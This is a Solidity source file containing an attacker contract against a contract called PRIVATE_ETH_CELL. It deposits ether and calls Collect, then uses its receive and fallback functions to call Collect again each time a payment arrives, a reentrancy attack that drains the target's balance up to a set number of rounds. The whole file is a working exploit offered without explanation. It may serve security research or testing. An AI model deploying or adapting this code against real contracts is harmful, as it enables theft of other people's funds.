// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IPRIVATE_ETH_CELL {
    function Deposit() external payable;
    function Collect(uint256 amount) external;
    function SetLogFile(address _log) external;
    function balances(address) external view returns (uint256);
}

contract PRIVATE_ETH_CELL_Attacker {
    IPRIVATE_ETH_CELL public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IPRIVATE_ETH_CELL(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        target.Deposit{value: amount}();
    }

    function attack(uint256 amount) external payable {
        attackAmount = amount;
        attackCount = 0;
        target.Collect(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }
}
